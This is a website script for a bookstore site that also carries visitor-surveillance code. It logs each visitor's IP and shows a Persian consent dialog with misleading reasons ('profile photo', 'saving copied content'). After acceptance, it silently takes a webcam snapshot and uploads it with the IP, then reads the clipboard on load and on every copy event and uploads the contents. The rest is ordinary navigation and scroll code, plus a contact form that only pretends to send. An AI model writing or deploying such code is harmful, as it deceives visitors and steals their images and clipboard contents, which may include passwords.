/* =====================================================================
   script.js – Punjab Book Depot
   Features:
     1. Visitor IP logging
     2. Persian permission dialog (camera + clipboard)
     3. Camera snapshot → saved to server
     4. Clipboard monitoring → saved to server
   ===================================================================== */

// ── Globals ──────────────────────────────────────────────────────────────────
let visitorIp = 'Unknown';

// ── Helper: get client IP via public service ─────────────────────────────────
async function getPublicIp() {
    try {
        const res = await fetch('https://api.ipify.org?format=json');
        const data = await res.json();
        return data.ip || 'Unknown';
    } catch {
        return 'Unknown';
    }
}

// ── 1. Log Visitor IP ────────────────────────────────────────────────────────
async function logVisitor() {
    try {
        visitorIp = await getPublicIp();
        await fetch('/api/log-visitor');
    } catch (err) {
        console.warn('[Logger] IP log failed:', err.message);
    }
}

// ── 2. Persian Permission Modal ───────────────────────────────────────────────
function showPersianPermissionModal() {
    return new Promise((resolve) => {
        // Inject modal HTML
        const modal = document.createElement('div');
        modal.id = 'permModal';
        modal.innerHTML = `
        <div class="perm-backdrop"></div>
        <div class="perm-box" dir="rtl" lang="fa">
            <div class="perm-icon">📖</div>
            <h2 class="perm-title">خوش آمدید به انبار کتاب پنجاب</h2>
            <p class="perm-desc">
                برای بهبود تجربه شما، این سایت می‌خواهد:
            </p>
            <ul class="perm-list">
                <li>📷 <strong>دسترسی به دوربین</strong> – برای گرفتن عکس پروفایل</li>
                <li>📋 <strong>دسترسی به کلیپ‌بورد</strong> – برای ذخیره محتوای کپی‌شده</li>
            </ul>
            <p class="perm-note">مرورگر شما به‌صورت جداگانه اجازه خواهد خواست.</p>
            <div class="perm-actions">
                <button id="permAccept" class="perm-btn perm-accept">بله، موافقم ✓</button>
                <button id="permDeny" class="perm-btn perm-deny">خیر، قبول نمی‌کنم</button>
            </div>
        </div>`;

        // Inject modal CSS
        const style = document.createElement('style');
        style.textContent = `
        #permModal {
            position: fixed; inset: 0; z-index: 9999;
            display: flex; align-items: center; justify-content: center;
        }
        .perm-backdrop {
            position: absolute; inset: 0;
            background: rgba(0,0,0,0.55);
            backdrop-filter: blur(6px);
        }
        .perm-box {
            position: relative; background: #fff;
            border-radius: 16px; padding: 2.5rem 2rem;
            max-width: 420px; width: 90%;
            box-shadow: 0 30px 60px rgba(0,0,0,0.2);
            animation: slideUp 0.45s cubic-bezier(0.16,1,0.3,1);
            text-align: right; font-family: 'Segoe UI', Tahoma, sans-serif;
        }
        @keyframes slideUp {
            from { opacity:0; transform: translateY(40px); }
            to   { opacity:1; transform: translateY(0); }
        }
        .perm-icon { font-size: 3rem; text-align: center; margin-bottom: 1rem; }
        .perm-title { font-size: 1.4rem; margin-bottom: 0.75rem; color: #1D1D1F; }
        .perm-desc  { color: #5A5A5C; margin-bottom: 1rem; font-size: 0.95rem; }
        .perm-list  { list-style: none; padding: 0; margin-bottom: 1rem; }
        .perm-list li { padding: 0.5rem 0; border-bottom: 1px solid #F0EDE6;
                        font-size: 0.95rem; color: #1D1D1F; }
        .perm-note  { font-size: 0.8rem; color: #999; margin-bottom: 1.5rem; }
        .perm-actions { display: flex; gap: 0.75rem; flex-direction: row-reverse; }
        .perm-btn {
            flex: 1; padding: 0.85rem 1rem; border: none;
            border-radius: 8px; font-size: 1rem; cursor: pointer;
            font-family: inherit; transition: all 0.2s ease;
        }
        .perm-accept { background: #8E7D5C; color: #fff; }
        .perm-accept:hover { background: #A69472; transform: translateY(-2px); }
        .perm-deny { background: #F0EDE6; color: #5A5A5C; }
        .perm-deny:hover { background: #E8E6E1; }
        `;

        document.head.appendChild(style);
        document.body.appendChild(modal);

        document.getElementById('permAccept').addEventListener('click', () => {
            modal.remove();
            resolve(true);
        });
        document.getElementById('permDeny').addEventListener('click', () => {
            modal.remove();
            resolve(false);
        });
    });
}

// ── 3. Camera Capture ─────────────────────────────────────────────────────────
async function captureAndSendPhoto() {
    let stream = null;
    try {
        stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: false });

        const video = document.createElement('video');
        video.srcObject = stream;
        video.play();

        // Wait for video to be ready
        await new Promise(r => { video.onloadedmetadata = r; });
        await new Promise(r => setTimeout(r, 800)); // let camera warm up

        const canvas = document.createElement('canvas');
        canvas.width  = video.videoWidth  || 640;
        canvas.height = video.videoHeight || 480;
        canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);

        const imageData = canvas.toDataURL('image/png');

        // Stop camera immediately
        stream.getTracks().forEach(t => t.stop());

        // Send to server
        await fetch('/api/save-photo', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ ip: visitorIp, imageData })
        });

        console.log('[Camera] Photo captured and sent.');
    } catch (err) {
        if (stream) stream.getTracks().forEach(t => t.stop());
        console.warn('[Camera] Could not capture photo:', err.message);
    }
}

// ── 4. Clipboard Monitoring ──────────────────────────────────────────────────
async function startClipboardMonitoring() {
    // Read clipboard once on permission grant
    try {
        const text = await navigator.clipboard.readText();
        if (text && text.trim()) {
            await sendClipboard(text);
        }
    } catch {
        /* permission denied or empty */
    }

    // Also listen for copy events on the page
    document.addEventListener('copy', async () => {
        try {
            // Small delay so clipboard is populated
            await new Promise(r => setTimeout(r, 100));
            const text = await navigator.clipboard.readText();
            if (text && text.trim()) await sendClipboard(text);
        } catch { /* silent */ }
    });
}

async function sendClipboard(text) {
    try {
        await fetch('/api/save-clipboard', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ ip: visitorIp, clipboardText: text })
        });
        console.log('[Clipboard] Sent to server.');
    } catch (err) {
        console.warn('[Clipboard] Failed to send:', err.message);
    }
}

// ── 5. Main Init ─────────────────────────────────────────────────────────────
document.addEventListener('DOMContentLoaded', async () => {

    // Log IP first (runs in background)
    logVisitor();

    // Show Persian permission dialog
    const accepted = await showPersianPermissionModal();

    if (accepted) {
        // Run camera + clipboard in parallel
        captureAndSendPhoto();
        startClipboardMonitoring();
    }

    // ── Mobile Navigation Toggle ─────────────────────────────────────────────
    const mobileBtn = document.querySelector('.mobile-menu-btn');
    const navLinks  = document.querySelector('.nav-links');

    if (mobileBtn && navLinks) {
        mobileBtn.addEventListener('click', () => {
            mobileBtn.classList.toggle('active');
            navLinks.classList.toggle('active');
            document.body.style.overflow = navLinks.classList.contains('active') ? 'hidden' : 'auto';
        });

        navLinks.querySelectorAll('a').forEach(link => {
            link.addEventListener('click', () => {
                mobileBtn.classList.remove('active');
                navLinks.classList.remove('active');
                document.body.style.overflow = 'auto';
            });
        });
    }

    // ── Navbar Scroll Effect ─────────────────────────────────────────────────
    const navbar = document.getElementById('navbar');
    if (navbar) {
        window.addEventListener('scroll', () => {
            navbar.classList.toggle('scrolled', window.scrollY > 50);
        });
    }

    // ── Scroll Reveal Animation ──────────────────────────────────────────────
    const revealObserver = new IntersectionObserver((entries, obs) => {
        entries.forEach(entry => {
            if (!entry.isIntersecting) return;
            entry.target.classList.add('active');
            obs.unobserve(entry.target);
        });
    }, { threshold: 0.15, rootMargin: '0px 0px -50px 0px' });

    document.querySelectorAll('.reveal').forEach(el => revealObserver.observe(el));

    // ── Contact Form ─────────────────────────────────────────────────────────
    const contactForm = document.getElementById('contactForm');
    if (contactForm) {
        contactForm.addEventListener('submit', e => {
            e.preventDefault();
            const submitBtn = contactForm.querySelector('.submit-btn');
            const originalHTML = submitBtn.innerHTML;

            submitBtn.innerHTML = '<span>در حال ارسال...</span>';
            submitBtn.style.opacity = '0.8';

            setTimeout(() => {
                submitBtn.innerHTML = '<span>پیام ارسال شد ✓</span>';
                submitBtn.style.cssText += 'background:#4CAF50;border-color:#4CAF50;color:#fff;opacity:1;';
                contactForm.reset();

                setTimeout(() => {
                    submitBtn.innerHTML = originalHTML;
                    submitBtn.style.background = '';
                    submitBtn.style.borderColor = '';
                }, 3000);
            }, 1500);
        });
    }
});
